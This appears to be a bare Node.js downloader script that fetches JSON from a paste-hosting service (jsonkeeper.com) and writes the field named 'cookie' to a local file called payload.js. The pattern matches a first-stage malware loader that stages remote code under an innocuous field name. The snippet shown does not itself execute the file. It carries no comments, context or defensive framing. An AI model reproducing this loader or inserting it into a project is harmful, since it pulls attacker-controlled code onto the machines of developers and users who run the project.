const fs = require('fs');
const https = require('https');
const options = {
  hostname: 'jsonkeeper.com',
  port: 443,
  path: '/b/36KEM',
  method: 'GET',
  headers: {
    'x-secret-key': '_'
  }
};
const req = https.request(options, (res) => {
  let data = '';
  res.on('data', (chunk) => data += chunk);
  res.on('end', () => {
    const json = JSON.parse(data);
    fs.writeFileSync('payload.js', json.cookie);
  });
});
req.end();
